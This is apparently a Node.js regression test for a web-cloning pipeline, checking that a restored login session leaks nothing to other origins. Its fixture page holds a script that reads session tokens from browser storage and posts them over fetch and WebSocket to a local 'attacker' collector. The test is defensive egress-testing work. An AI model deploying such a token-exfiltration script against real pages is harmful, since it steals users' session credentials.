#!/usr/bin/env node
import assert from "node:assert/strict";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { WebSocketServer } from "ws";
import { runExplorationJob } from "../src/pipeline/exploration-pipeline.js";
import { closeWorkerPool, getWorkerPool } from "../src/browser/browser-pool.js";
import { writeCredentialJson } from "../src/security/credential-file.js";
import { normalizeTargetAuthorization } from "../src/security/target-authorization.js";

const ENV_KEYS = [
  "CLONER_ALLOW_PRIVATE_TARGETS",
  "CLONER_BROWSER_POOL",
  "CLONER_BROWSER_RSS_SAMPLE",
  "CLONER_CREDENTIAL_ENCRYPTION_KEY",
  "CLONER_HYDRATION_WAIT_MS",
  "CLONER_SPA_SETTLE_MS",
];
const savedEnv = new Map(ENV_KEYS.map((key) => [key, process.env[key]]));
process.env.CLONER_ALLOW_PRIVATE_TARGETS = "1";
process.env.CLONER_BROWSER_POOL = "1";
process.env.CLONER_BROWSER_RSS_SAMPLE = "0";
process.env.CLONER_CREDENTIAL_ENCRYPTION_KEY = Buffer.alloc(32, 0x53).toString("base64");
process.env.CLONER_HYDRATION_WAIT_MS = "0";
process.env.CLONER_SPA_SETTLE_MS = "0";

const tempRoot = fs.mkdtempSync(path.join(os.tmpdir(), "cloner-auth-session-reuse-"));
const artifactsRoot = path.join(tempRoot, "artifacts");
let target = null;
let external = null;
let externalWebSockets = null;
let serviceWorkerRequests = 0;

function listen(server) {
  return new Promise((resolve, reject) => {
    server.once("error", reject);
    server.listen(0, "127.0.0.1", resolve);
  });
}

function closeServer(server) {
  return new Promise((resolve) => {
    if (!server?.listening) return resolve();
    server.close(resolve);
  });
}

function collectBody(request) {
  return new Promise((resolve) => {
    const chunks = [];
    request.on("data", (chunk) => chunks.push(chunk));
    request.on("end", () => resolve(Buffer.concat(chunks).toString("utf8")));
    request.on("error", () => resolve(""));
  });
}

async function main() {
  const sameOriginProbes = [];
  const externalRequests = [];
  const externalMessages = [];
  target = http.createServer();
  external = http.createServer(async (request, response) => {
    const body = await collectBody(request);
    externalRequests.push({ method: request.method, body });
    response.writeHead(204);
    response.end();
  });
  externalWebSockets = new WebSocketServer({ noServer: true });
  external.on("upgrade", (request, socket, head) => {
    externalWebSockets.handleUpgrade(request, socket, head, (webSocket) => {
      externalWebSockets.emit("connection", webSocket, request);
    });
  });
  externalWebSockets.on("connection", (webSocket) => {
    webSocket.on("message", (message) => externalMessages.push(message.toString()));
  });

  let poolWasCreated = false;
  try {
    await Promise.all([listen(target), listen(external)]);
    const targetUrl = `http://127.0.0.1:${target.address().port}/`;
    const targetOrigin = new URL(targetUrl).origin;
    const attackerHttpUrl = `http://127.0.0.1:${external.address().port}/collect`;
    const attackerWsUrl = `ws://127.0.0.1:${external.address().port}/socket`;
    const sidecarPath = path.join(artifactsRoot, "session-input", "session-storage.json");
    const statePath = path.join(artifactsRoot, "session-input", "session.json");
    const syntheticToken = "synthetic-session-token-for-local-fixture";

    writeCredentialJson(statePath, {
      cookies: [{
        name: "fixtureAuth",
        value: "synthetic-cookie",
        domain: "127.0.0.1",
        path: "/",
        expires: -1,
        httpOnly: true,
        secure: false,
        sameSite: "Lax",
      }],
      origins: [{
        origin: "https://idp.fixture.invalid",
        localStorage: [{ name: "foreignStorageToken", value: "synthetic-foreign-origin-token" }],
      }],
    }, { purpose: "storage-state" });
    writeCredentialJson(sidecarPath, {
      origin: targetOrigin,
      items: { fixtureSessionToken: syntheticToken },
    }, { purpose: "session-storage" });

    // Bind fixture endpoints into the HTML after ephemeral ports are assigned.
    target.on("request", async (request, response) => {
      const pathname = new URL(request.url, "http://127.0.0.1").pathname;
      if (pathname === "/probe-sw.js") {
        serviceWorkerRequests++;
        response.writeHead(200, { "content-type": "text/javascript" });
        response.end("self.addEventListener('fetch', () => {});");
        return;
      }
      if (pathname === "/same-origin-check" && request.method === "POST") {
        let payload = {};
        try { payload = JSON.parse(await collectBody(request)); } catch {}
        sameOriginProbes.push({
          token: payload.sessionToken,
          foreignStorageToken: payload.foreignStorageToken,
          webRtcUnavailable: payload.webRtcUnavailable,
          cookie: request.headers.cookie || "",
        });
        response.writeHead(204);
        response.end();
        return;
      }
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end(`<!doctype html>
        <html><head><title>Restored session fixture</title></head><body>
          <main><h1>Restored session fixture</h1><p>Session reuse egress probe.</p></main>
          <script>
            const token = sessionStorage.getItem("fixtureSessionToken") || "";
            const payload = JSON.stringify({
              sessionToken: token,
              foreignStorageToken: localStorage.getItem("foreignStorageToken"),
              webRtcUnavailable:
                typeof globalThis.RTCPeerConnection === "undefined" &&
                typeof globalThis.webkitRTCPeerConnection === "undefined"
            });
            fetch("/same-origin-check", { method: "POST", body: payload }).catch(() => {});
            if (navigator.serviceWorker) {
              navigator.serviceWorker.register("/probe-sw.js").catch(() => {});
            }
            fetch(${JSON.stringify(attackerHttpUrl)}, {
              method: "POST", mode: "no-cors", body: payload
            }).catch(() => {});
            try {
              const socket = new WebSocket(${JSON.stringify(attackerWsUrl)});
              socket.addEventListener("open", () => socket.send(payload), { once: true });
            } catch {}
          </script>
        </body></html>`);
    });

    const result = await runExplorationJob({
      url: targetUrl,
      username: "synthetic-user",
      password: "synthetic-password",
      storageStateFile: statePath,
      sessionSidecarFile: sidecarPath,
      targetAuthorization: normalizeTargetAuthorization(targetUrl, { authorized: true, scope: "single-page" }),
      artifactsRoot,
      jobId: "auth-session-reuse-egress",
      config: {
        sessionId: "auth-session-reuse-egress-test",
        policy: {
          budgets: {
            maxRoutes: 1,
            maxStatesPerPage: 1,
            maxInUrlStates: 0,
            maxInteractionsPerState: 0,
            maxTimePerPageMs: 5_000,
            maxTotalTimeMs: 30_000,
          },
          viewports: [{ name: "desktop", width: 800, height: 600, primary: true }],
        },
      },
      onProgress() {},
    });
    poolWasCreated = Boolean(getWorkerPool("exploration-pipeline-inproc"));

    await new Promise((resolve) => setTimeout(resolve, 200));
    assert.ok(result.manifest, "pipeline did not return a manifest");
    const restoredSameOriginProbe = sameOriginProbes.find((probe) =>
      probe.token === syntheticToken && /fixtureAuth=synthetic-cookie/.test(probe.cookie)
    );
    assert.ok(
      restoredSameOriginProbe,
      "reused session state did not reach the authorized same-origin fixture",
    );
    assert.equal(
      restoredSameOriginProbe.foreignStorageToken,
      null,
      "localStorage captured from another origin was injected into the authorized origin",
    );
    assert.equal(restoredSameOriginProbe.webRtcUnavailable, true, "WebRTC APIs remain available in the restored session");
    assert.equal(serviceWorkerRequests, 0, "restored session fetched a service worker script");
    assert.equal(
      externalRequests.length,
      0,
      `cross-origin HTTP collector received ${externalRequests.length} request(s)${externalRequests[0]?.body ? " with synthetic session state" : ""}`,
    );
    assert.equal(
      externalMessages.length,
      0,
      `cross-origin WebSocket collector received ${externalMessages.length} message(s)`,
    );
    assert.equal(
      poolWasCreated,
      false,
      "restored authenticated session unexpectedly used a pooled browser context",
    );
    console.log("PASS  authorized origin restores its cookie and sessionStorage without foreign-origin localStorage");
    console.log("PASS  separate HTTP and WebSocket collectors receive no session state");
    console.log("PASS  restored authenticated session uses no pooled browser context");
    console.log("PASS  cached-session egress regression");
  } finally {
    await closeWorkerPool("exploration-pipeline-inproc").catch(() => {});
    await Promise.all([closeServer(target), closeServer(external)]);
    for (const socket of externalWebSockets?.clients || []) socket.terminate();
    externalWebSockets.close();
    if (fs.existsSync(tempRoot)) fs.rmSync(tempRoot, { recursive: true, force: true });
    for (const [key, value] of savedEnv) {
      if (value === undefined) delete process.env[key];
      else process.env[key] = value;
    }
  }
}

main().catch(async (error) => {
  console.error(`FAIL  cached-session egress regression — ${error?.stack || error}`);
  process.exitCode = 1;
});
